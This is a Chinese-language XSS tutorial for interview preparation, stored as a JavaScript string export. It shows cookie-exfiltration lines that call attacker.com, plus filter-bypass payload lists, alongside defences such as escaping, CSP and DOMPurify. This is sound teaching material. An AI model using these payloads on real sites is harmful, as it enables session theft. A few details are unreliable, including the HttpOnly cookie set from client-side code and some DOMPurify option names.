const n=`---
title: "XSS 攻击与防护深度解析：原理、类型与实战"
category: "Network"
tags: ["xss", "security", "attack", "sanitization", "csp"]
difficulty: "中等"
---

# XSS 攻击与防护深度解析：原理、类型与实战

> **本文目标**：深入理解 XSS 攻击的原理、类型、利用方式，以及在实际开发中的防护策略和最佳实践。  
> **面试定位**：前端安全面试核心考点，考察对 Web 安全机制的理解和工程实践能力。

---

## 目录

1. [从问题出发：什么是 XSS 攻击？](#一从问题出发什么是-xss-攻击)
2. [XSS 攻击原理：浏览器如何被利用？](#二xss-攻击原理浏览器如何被利用)
3. [XSS 类型详解：存储型、反射型、DOM 型](#三xss-类型详解存储型反射型dom-型)
4. [XSS 攻击向量：常见利用方式](#四xss-攻击向量常见利用方式)
5. [XSS 防护策略：多层防御体系](#五xss-防护策略多层防御体系)
6. [框架安全机制：React/Vue 的自动转义](#六框架安全机制reactvue-的自动转义)
7. [CSP：内容安全策略详解](#七csp内容安全策略详解)
8. [DOM 净化：DOMPurify 实战](#八dom-净化dompurify-实战)
9. [面试视角：常见追问与回答层次](#九面试视角常见追问与回答层次)
10. [总结与知识图谱](#十总结与知识图谱)

---

## 一、从问题出发：什么是 XSS 攻击？

### 1.1 场景还原

\`\`\`javascript
// 场景：评论系统
// 用户提交评论
const commentInput = "<script>alert('XSS')<\/script>";

// 服务器存储评论
// 其他用户访问页面时，评论被渲染
// <div class="comment"><script>alert('XSS')<\/script></div>

// 浏览器执行恶意脚本
// 用户看到弹窗
\`\`\`

### 1.2 XSS 的危害

\`\`\`javascript
// XSS 攻击可以：

// 1. 窃取用户 Cookie
document.cookie; // 获取所有 Cookie
// 发送到攻击者服务器
new Image().src = 'http://attacker.com/steal?cookie=' + document.cookie;

// 2. 窃取敏感信息
// 读取表单数据、LocalStorage、SessionStorage
const data = localStorage.getItem('token');

// 3. 劫持用户会话
// 修改页面内容，欺骗用户
document.body.innerHTML = '<div>请重新登录</div>';

// 4. 发起 CSRF 攻击
// 利用用户身份发送恶意请求

// 5. 植入恶意代码
// 挖矿脚本、广告注入
\`\`\`

### 1.3 XSS 的本质

\`\`\`
XSS 本质：
    ├── 攻击者将恶意脚本注入到网页中
    ├── 浏览器信任并执行该脚本
    ├── 脚本在用户浏览器中运行，获取敏感信息或执行恶意操作
    └── 核心问题：用户输入未经过滤直接渲染
\`\`\`

---

## 二、XSS 攻击原理：浏览器如何被利用？

### 2.1 浏览器的信任模型

\`\`\`javascript
// 浏览器信任模型：
// 1. 信任同源页面的所有脚本
// 2. 信任页面中的所有内联脚本
// 3. 信任通过 src 加载的脚本

// 问题：浏览器无法区分正常脚本和恶意脚本
// 如果恶意脚本被注入到页面中，浏览器会执行它

// 示例：
// 页面中有一个评论区
// 用户提交恶意评论后，评论被存储并渲染
// 浏览器执行评论中的脚本
\`\`\`

### 2.2 脚本执行的条件

\`\`\`javascript
// 脚本执行的条件：

// 1. 脚本被包含在 <script> 标签中
<script>alert('XSS')<\/script>

// 2. 脚本通过事件处理器执行
<div onclick="alert('XSS')">点击</div>

// 3. 脚本通过 JavaScript URL 执行
<a href="javascript:alert('XSS')">点击</a>

// 4. 脚本通过 innerHTML 注入
document.getElementById('content').innerHTML = "<script>alert('XSS')<\/script>";

// 5. 脚本通过 eval 执行
eval("alert('XSS')");
\`\`\`

### 2.3 浏览器的安全限制

\`\`\`javascript
// 浏览器的安全限制：

// 1. 同源策略：限制跨域脚本访问
// 2. CSP（内容安全策略）：限制脚本来源
// 3. HttpOnly Cookie：防止脚本读取 Cookie
// 4. 自动转义：现代框架自动转义用户输入

// 但这些限制可以被绕过：
// - 同源策略可以通过 XSS 绕过（脚本在同源页面执行）
// - CSP 配置不当可以被绕过
// - 用户输入未过滤可以绕过自动转义
\`\`\`

---

## 三、XSS 类型详解：存储型、反射型、DOM 型

### 3.1 存储型 XSS（持久型 XSS）

\`\`\`javascript
// 存储型 XSS 流程：

// 步骤 1：攻击者提交恶意脚本
// 用户在评论区输入：
// <script>new Image().src='http://attacker.com/steal?cookie='+document.cookie<\/script>

// 步骤 2：服务器存储脚本
// 服务器将评论存储到数据库

// 步骤 3：其他用户访问页面
// 页面从数据库读取评论并渲染
// <div class="comment">
//   <script>new Image().src='http://attacker.com/steal?cookie='+document.cookie<\/script>
// </div>

// 步骤 4：浏览器执行脚本
// 所有访问该页面的用户都会受到攻击

// 危害：高，影响所有用户
\`\`\`

### 3.2 反射型 XSS（非持久型 XSS）

\`\`\`javascript
// 反射型 XSS 流程：

// 步骤 1：攻击者构造恶意 URL
// http://example.com/search?keyword=<script>alert('XSS')<\/script>

// 步骤 2：用户点击链接
// 用户收到包含恶意链接的邮件或消息

// 步骤 3：服务器反射脚本
// 服务器将 URL 参数直接渲染到页面
// <div>搜索结果：<script>alert('XSS')<\/script></div>

// 步骤 4：浏览器执行脚本
// 只有点击链接的用户受到攻击

// 危害：中，需要用户交互

// 示例：搜索页面
app.get('/search', (req, res) => {
  const keyword = req.query.keyword;
  // 直接渲染，未过滤
  res.send(\`<div>搜索结果：\${keyword}</div>\`);
});
\`\`\`

### 3.3 DOM 型 XSS（基于 DOM 的 XSS）

\`\`\`javascript
// DOM 型 XSS 流程：

// 步骤 1：攻击者构造恶意 URL
// http://example.com/page?name=<script>alert('XSS')<\/script>

// 步骤 2：用户访问页面
// 页面加载后，JavaScript 读取 URL 参数

// 步骤 3：JavaScript 直接使用参数
// 前端代码：
const name = new URLSearchParams(location.search).get('name');
document.getElementById('user-name').innerHTML = name;

// 步骤 4：浏览器执行脚本
// innerHTML 将脚本解析并执行

// 危害：中，只在前端执行，服务器不知道

// 关键区别：
// - 存储型/反射型：服务器参与，脚本从服务器返回
// - DOM 型：服务器不参与，脚本在前端生成
\`\`\`

### 3.4 三种 XSS 类型对比

| 类型 | 存储位置 | 传播方式 | 危害程度 | 示例场景 |
|------|----------|----------|----------|----------|
| **存储型** | 服务器数据库 | 页面渲染 | 高 | 评论区、论坛、留言板 |
| **反射型** | URL 参数 | 点击链接 | 中 | 搜索框、URL 参数 |
| **DOM 型** | 前端 JavaScript | 页面加载 | 中 | 单页应用、客户端渲染 |

---

## 四、XSS 攻击向量：常见利用方式

### 4.1 标签注入

\`\`\`javascript
// 标签注入：

// 1. <script> 标签
<script>alert('XSS')<\/script>

// 2. <img> 标签（无需闭合）
<img src=x onerror=alert('XSS')>

// 3. <svg> 标签
<svg onload=alert('XSS')>

// 4. <iframe> 标签
<iframe src="javascript:alert('XSS')">

// 5. <a> 标签
<a href="javascript:alert('XSS')">点击</a>

// 6. <body> 标签
<body onload=alert('XSS')>

// 7. <div> 标签
<div onmouseover=alert('XSS')>悬停</div>
\`\`\`

### 4.2 事件处理器

\`\`\`javascript
// 事件处理器：

// 1. 鼠标事件
onclick="alert('XSS')"
onmouseover="alert('XSS')"
onmousedown="alert('XSS')"
onmouseup="alert('XSS')"

// 2. 键盘事件
onkeydown="alert('XSS')"
onkeyup="alert('XSS')"
onkeypress="alert('XSS')"

// 3. 页面事件
onload="alert('XSS')"
onunload="alert('XSS')"
onerror="alert('XSS')"

// 4. 表单事件
onsubmit="alert('XSS')"
onfocus="alert('XSS')"
onblur="alert('XSS')"
\`\`\`

### 4.3 JavaScript 协议

\`\`\`javascript
// JavaScript 协议：

// 1. <a> 标签
<a href="javascript:alert('XSS')">点击</a>

// 2. <iframe> 标签
<iframe src="javascript:alert('XSS')">

// 3. <img> 标签
<img src="javascript:alert('XSS')">

// 4. CSS 表达式（现代浏览器已禁用）
background: url(javascript:alert('XSS'));
\`\`\`

### 4.4 绕过技巧

\`\`\`javascript
// 绕过技巧：

// 1. 大小写混合
<ScRiPt>alert('XSS')<\/ScRiPt>

// 2. 编码绕过
// HTML 实体编码
&#x3C;script&#x3E;alert('XSS')&#x3C;/script&#x3E;

// URL 编码
%3Cscript%3Ealert('XSS')%3C/script%3E

// Unicode 编码
\\u003Cscript\\u003Ealert('XSS')\\u003C/script\\u003E

// 3. 标签拆分
<scr<script>ipt>alert('XSS')</scr<\/script>ipt>

// 4. 使用注释
<script><!--<\/script><script>alert('XSS')<\/script>

// 5. 使用 SVG
<svg><script>alert('XSS')<\/script></svg>

// 6. 使用 MathML
<math><mi><script>alert('XSS')<\/script></mi></math>
\`\`\`

---

## 五、XSS 防护策略：多层防御体系

### 5.1 输入过滤

\`\`\`javascript
// 输入过滤：
// 在用户输入时进行过滤，移除或转义危险字符

function sanitizeInput(input) {
  if (!input) return '';
  
  return input
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#x27;')
    .replace(/\\//g, '&#x2F;');
}

// 使用示例
const userInput = "<script>alert('XSS')<\/script>";
const safeInput = sanitizeInput(userInput);
// 结果：&lt;script&gt;alert(&#x27;XSS&#x27;)&lt;/script&gt;

// 注意：输入过滤应在服务器端进行
// 客户端过滤可以被绕过
\`\`\`

### 5.2 输出转义

\`\`\`javascript
// 输出转义：
// 在渲染用户输入时进行转义

// ✅ 使用 textContent 代替 innerHTML
document.getElementById('result').textContent = userInput;

// ✅ 使用 createTextNode
const textNode = document.createTextNode(userInput);
document.getElementById('result').appendChild(textNode);

// ✅ 使用模板字符串转义
function escapeHtml(str) {
  const div = document.createElement('div');
  div.textContent = str;
  return div.innerHTML;
}

// ❌ 错误：直接使用 innerHTML
document.getElementById('result').innerHTML = userInput;
\`\`\`

### 5.3 上下文感知转义

\`\`\`javascript
// 不同上下文需要不同的转义方式：

// 1. HTML 上下文
// 转义 <, >, &, ", '
const htmlSafe = userInput
  .replace(/&/g, '&amp;')
  .replace(/</g, '&lt;')
  .replace(/>/g, '&gt;')
  .replace(/"/g, '&quot;')
  .replace(/'/g, '&#x27;');

// 2. JavaScript 上下文
// 转义引号、反斜杠、换行
const jsSafe = JSON.stringify(userInput);

// 3. URL 上下文
// 使用 encodeURIComponent
const urlSafe = encodeURIComponent(userInput);

// 4. CSS 上下文
// 转义特殊字符
const cssSafe = userInput.replace(/[\\\\'"()]/g, '\\\\$&');
\`\`\`

### 5.4 HttpOnly Cookie

\`\`\`javascript
// HttpOnly Cookie：
// 防止 JavaScript 读取 Cookie

// 设置 HttpOnly Cookie
document.cookie = 'session=abc123; HttpOnly';

// 或在服务器端设置
res.setHeader('Set-Cookie', 'session=abc123; HttpOnly; Secure; SameSite=Strict');

// 效果：
// document.cookie 无法读取 HttpOnly Cookie
// XSS 攻击无法窃取 HttpOnly Cookie

// 安全标志组合：
// HttpOnly: 防止 JS 读取
// Secure: 只在 HTTPS 下传输
// SameSite: 控制跨站发送
\`\`\`

---

## 六、框架安全机制：React/Vue 的自动转义

### 6.1 React 的自动转义

\`\`\`javascript
// React 自动转义：

// ✅ 安全：JSX 自动转义
function UserComment({ comment }) {
  return <div>{comment}</div>;
}

// 即使 comment = "<script>alert('XSS')<\/script>"
// React 会转义为：&lt;script&gt;alert(&#x27;XSS&#x27;)&lt;/script&gt;

// ❌ 危险：使用 dangerouslySetInnerHTML
function UnsafeComment({ comment }) {
  return <div dangerouslySetInnerHTML={{ __html: comment }} />;
}

// 必须手动转义
import DOMPurify from 'dompurify';

function SafeComment({ comment }) {
  const cleanComment = DOMPurify.sanitize(comment);
  return <div dangerouslySetInnerHTML={{ __html: cleanComment }} />;
}
\`\`\`

### 6.2 Vue 的自动转义

\`\`\`javascript
// Vue 自动转义：

// ✅ 安全：模板语法自动转义
<template>
  <div>{{ comment }}</div>
</template>

// 即使 comment = "<script>alert('XSS')<\/script>"
// Vue 会转义为：&lt;script&gt;alert(&#x27;XSS&#x27;)&lt;/script&gt;

// ❌ 危险：使用 v-html
<template>
  <div v-html="comment"></div>
</template>

// 必须手动转义
import DOMPurify from 'dompurify';

export default {
  computed: {
    cleanComment() {
      return DOMPurify.sanitize(this.comment);
    }
  }
};
\`\`\`

### 6.3 框架安全总结

| 框架 | 自动转义 | 危险 API | 解决方案 |
|------|----------|----------|----------|
| **React** | JSX 表达式 | dangerouslySetInnerHTML | DOMPurify |
| **Vue** | {{ }} 插值 | v-html | DOMPurify |
| **Angular** | {{ }} 插值 | [innerHTML] | DomSanitizer |

---

## 七、CSP：内容安全策略详解

### 7.1 CSP 的作用

\`\`\`javascript
// CSP（Content Security Policy）：
// 限制页面中脚本、样式、图片等资源的来源

// 目标：
// 1. 防止 XSS 攻击
// 2. 防止数据泄露
// 3. 防止恶意资源加载

// 工作原理：
// 1. 服务器设置 CSP 响应头
// 2. 浏览器根据 CSP 规则验证资源来源
// 3. 不符合规则的资源被阻止加载
\`\`\`

### 7.2 CSP 指令详解

\`\`\`javascript
// CSP 常见指令：

// 1. default-src：默认资源来源
Content-Security-Policy: default-src 'self'

// 2. script-src：脚本来源
Content-Security-Policy: script-src 'self' 'strict-dynamic'

// 3. style-src：样式来源
Content-Security-Policy: style-src 'self' 'unsafe-inline'

// 4. img-src：图片来源
Content-Security-Policy: img-src 'self' data:

// 5. font-src：字体来源
Content-Security-Policy: font-src 'self'

// 6. connect-src：网络请求来源
Content-Security-Policy: connect-src 'self' https://api.example.com

// 7. frame-src：iframe 来源
Content-Security-Policy: frame-src 'none'

// 8. object-src：插件来源（Flash 等）
Content-Security-Policy: object-src 'none'

// 9. base-uri：基础 URI
Content-Security-Policy: base-uri 'self'

// 10. form-action：表单提交目标
Content-Security-Policy: form-action 'self'
\`\`\`

### 7.3 CSP 配置示例

\`\`\`javascript
// 严格模式（推荐用于生产环境）
Content-Security-Policy: 
  default-src 'none';
  script-src 'self' 'strict-dynamic';
  style-src 'self' 'unsafe-inline';
  img-src 'self' data:;
  font-src 'self';
  connect-src 'self';
  frame-src 'none';
  object-src 'none';
  base-uri 'self';
  form-action 'self';

// 宽松模式（开发环境）
Content-Security-Policy: 
  default-src 'self';
  script-src 'self' 'unsafe-inline' 'unsafe-eval';
  style-src 'self' 'unsafe-inline';
  img-src 'self' data: *;
  connect-src 'self' *;

// 报告模式（不阻止，只报告）
Content-Security-Policy-Report-Only: 
  default-src 'self';
  script-src 'self';
  report-uri /csp-report;
\`\`\`

### 7.4 CSP 与 XSS 防护

\`\`\`javascript
// CSP 如何防止 XSS：

// 1. 禁止内联脚本
// script-src 'self' 会阻止 <script>alert('XSS')<\/script>

// 2. 禁止 eval
// script-src 'self' 会阻止 eval("alert('XSS')")

// 3. 禁止 unsafe-inline
// style-src 'self' 会阻止内联样式

// 4. 限制脚本来源
// script-src 'self' https://trusted.com 只允许特定来源的脚本

// 5. strict-dynamic
// 允许由可信脚本加载的脚本
// 解决动态加载脚本的问题
\`\`\`

---

## 八、DOM 净化：DOMPurify 实战

### 8.1 DOMPurify 简介

\`\`\`javascript
// DOMPurify：
// 一个开源的 DOM 净化库
// 用于过滤用户输入中的恶意脚本

// 特点：
// 1. 基于 DOM 解析，准确识别 HTML
// 2. 白名单机制，只允许安全的标签和属性
// 3. 支持 SVG、MathML
// 4. 可配置规则
\`\`\`

### 8.2 DOMPurify 使用示例

\`\`\`javascript
// 安装
npm install dompurify

// 引入
import DOMPurify from 'dompurify';

// 基础用法
const dirtyInput = "<script>alert('XSS')<\/script><p>安全内容</p>";
const cleanInput = DOMPurify.sanitize(dirtyInput);
// 结果：<p>安全内容</p>

// React 中使用
function SafeComment({ comment }) {
  const cleanComment = DOMPurify.sanitize(comment);
  return <div dangerouslySetInnerHTML={{ __html: cleanComment }} />;
}

// Vue 中使用
export default {
  computed: {
    cleanComment() {
      return DOMPurify.sanitize(this.comment);
    }
  }
};

// Node.js 中使用（需要 JSDOM）
const { JSDOM } = require('jsdom');
const window = new JSDOM('').window;
const DOMPurify = require('dompurify')(window);

const clean = DOMPurify.sanitize(dirtyInput);
\`\`\`

### 8.3 DOMPurify 配置

\`\`\`javascript
// DOMPurify 配置选项：

// 1. ALLOWED_TAGS：允许的标签
DOMPurify.sanitize(input, {
  ADD_TAGS: ['my-custom-tag'],
  REMOVE_TAGS: ['script', 'iframe']
});

// 2. ALLOWED_ATTR：允许的属性
DOMPurify.sanitize(input, {
  ADD_ATTR: ['data-custom'],
  REMOVE_ATTR: ['onclick', 'onload']
});

// 3. FORBID_ATTR：禁止的属性
DOMPurify.sanitize(input, {
  FORBID_ATTR: ['on*', 'href', 'src']
});

// 4. FORBID_TAGS：禁止的标签
DOMPurify.sanitize(input, {
  FORBID_TAGS: ['script', 'style', 'iframe']
});

// 5. USE_PROFILES：使用预设配置
DOMPurify.sanitize(input, {
  USE_PROFILES: { html: true, svg: true, mathml: true }
});

// 6. SANITIZE_DOM：是否净化 DOM
DOMPurify.sanitize(input, {
  SANITIZE_DOM: true
});
\`\`\`

---

## 九、面试视角：常见追问与回答层次

### 9.1 关键词速查

| 关键词 | 说明 | 面试指向 |
|--------|------|---------|
| **XSS** | 跨站脚本攻击，注入恶意脚本 | 基础概念 |
| **存储型 XSS** | 恶意脚本存储在服务器 | 核心概念 |
| **反射型 XSS** | 恶意脚本通过 URL 参数反射 | 核心概念 |
| **DOM 型 XSS** | 恶意脚本在前端生成 | 核心概念 |
| **输入过滤** | 过滤用户输入中的危险字符 | 防护策略 |
| **输出转义** | 渲染时转义特殊字符 | 防护策略 |
| **CSP** | 内容安全策略，限制资源来源 | 深入理解 |
| **DOMPurify** | DOM 净化库，过滤恶意内容 | 工程实践 |
| **HttpOnly** | Cookie 安全标志，防止 JS 读取 | 安全机制 |

### 9.2 分层次回答范例

#### Q：什么是 XSS 攻击？有哪些类型？

**合格回答（P5）**：
> XSS 是跨站脚本攻击，攻击者在网页中注入恶意脚本。常见类型有存储型、反射型和 DOM 型。

**良好回答（P6）**：
> XSS（Cross-Site Scripting）是一种注入攻击，攻击者将恶意 JavaScript 代码注入到网页中，当用户访问时脚本在浏览器中执行。XSS 主要分为三种类型：1）存储型 XSS：恶意脚本存储在服务器数据库中，所有访问该页面的用户都会受到攻击；2）反射型 XSS：恶意脚本通过 URL 参数传递，服务器直接反射到页面，只有点击链接的用户受到攻击；3）DOM 型 XSS：恶意脚本在前端 JavaScript 中生成，服务器不参与。

**优秀回答（P6+/P7）**：
> XSS 攻击的本质是浏览器无法区分正常脚本和恶意脚本，当用户输入未经过滤直接渲染时，恶意脚本被执行。三种类型的核心区别在于脚本的存储和传播方式：存储型 XSS 将脚本存储在服务器数据库中，通过页面渲染传播，危害最大；反射型 XSS 将脚本放在 URL 参数中，通过点击链接传播，需要用户交互；DOM 型 XSS 在前端 JavaScript 中动态生成脚本，服务器不知道脚本的存在。三种类型的共同点是都需要用户输入未被正确过滤，最终在浏览器中执行。

#### Q：如何防止 XSS 攻击？

**优秀回答**：
> XSS 防护需要多层防御体系：

> 1）**输入过滤**：在服务器端对用户输入进行严格过滤，移除或转义 \`<\`, \`>\`, \`&\`, \`"\`, \`'\` 等危险字符。

> 2）**输出转义**：在渲染用户输入时进行转义，使用 \`textContent\` 代替 \`innerHTML\`，框架的自动转义机制。

> 3）**上下文感知转义**：根据不同的上下文（HTML、JavaScript、URL、CSS）使用不同的转义方式。

> 4）**CSP（内容安全策略）**：通过 HTTP 响应头限制脚本来源，禁止内联脚本和 eval，只允许可信来源的脚本。

> 5）**HttpOnly Cookie**：设置 Cookie 的 HttpOnly 标志，防止 JavaScript 读取敏感 Cookie。

> 6）**使用安全库**：使用 DOMPurify 等库处理富文本内容，过滤恶意标签和属性。

> 7）**框架安全机制**：利用 React、Vue 等框架的自动转义机制，避免使用 \`dangerouslySetInnerHTML\` 和 \`v-html\`，如果必须使用，先进行 DOM 净化。

#### Q：React/Vue 是如何防止 XSS 的？

**优秀回答**：
> React 和 Vue 通过自动转义机制防止 XSS：

> React 的 JSX 表达式会自动转义特殊字符，\`{userInput}\` 中的 \`<\`, \`>\`, \`&\` 等会被转义为 HTML 实体。只有使用 \`dangerouslySetInnerHTML\` 时才会跳过转义，此时需要手动使用 DOMPurify 进行净化。

> Vue 的模板插值 \`{{ userInput }}\` 同样会自动转义，\`v-html\` 指令会跳过转义，需要配合 DOMPurify 使用。

> 框架的自动转义机制是第一道防线，但不是唯一防线。开发者仍需要注意：1）避免使用危险 API；2）对用户输入进行服务器端验证；3）配置 CSP；4）设置 HttpOnly Cookie。

---

## 十、总结与知识图谱

### 10.1 XSS 攻击与防护架构图

\`\`\`
XSS 攻击与防护体系
    │
    ├── 攻击类型
    │     ├── 存储型 XSS（持久化）
    │     ├── 反射型 XSS（URL 参数）
    │     └── DOM 型 XSS（前端生成）
    │
    ├── 攻击向量
    │     ├── 标签注入（<script>, <img>, <svg>）
    │     ├── 事件处理器（onclick, onload）
    │     ├── JavaScript 协议（javascript:）
    │     └── 绕过技巧（编码、大小写、标签拆分）
    │
    ├── 防护策略
    │     ├── 输入过滤（服务器端）
    │     ├── 输出转义（渲染时）
    │     ├── 上下文感知转义
    │     ├── CSP（内容安全策略）
    │     ├── HttpOnly Cookie
    │     └── DOM 净化（DOMPurify）
    │
    └── 框架安全
          ├── React：JSX 自动转义，dangerouslySetInnerHTML
          └── Vue：{{ }} 自动转义，v-html
\`\`\`

### 10.2 XSS 防护 Checklist

\`\`\`
✅ 输入验证
   ├── 服务器端过滤危险字符
   ├── 使用白名单验证输入格式
   └── 限制输入长度

✅ 输出转义
   ├── 使用 textContent 代替 innerHTML
   ├── 框架自动转义（React JSX, Vue {{ }}）
   └── 避免使用 dangerouslySetInnerHTML / v-html

✅ CSP 配置
   ├── 禁止内联脚本（script-src 'self'）
   ├── 禁止 eval（script-src 'self'）
   ├── 使用 strict-dynamic 支持动态加载
   └── 设置 report-uri 监控违规

✅ Cookie 安全
   ├── 设置 HttpOnly 标志
   ├── 设置 Secure 标志
   └── 设置 SameSite=Strict

✅ 富文本处理
   ├── 使用 DOMPurify 净化内容
   ├── 配置白名单标签和属性
   └── 服务端再次验证

✅ 安全审计
   ├── 定期扫描代码
   ├── 使用安全检测工具
   └── 安全测试（渗透测试）
\`\`\`

---

> **更新日志**
> - 2026-07-01: 从基础版升级为深度解析版本，增加攻击原理、攻击向量、绕过技巧、框架安全机制和面试问答
`;export{n as default};
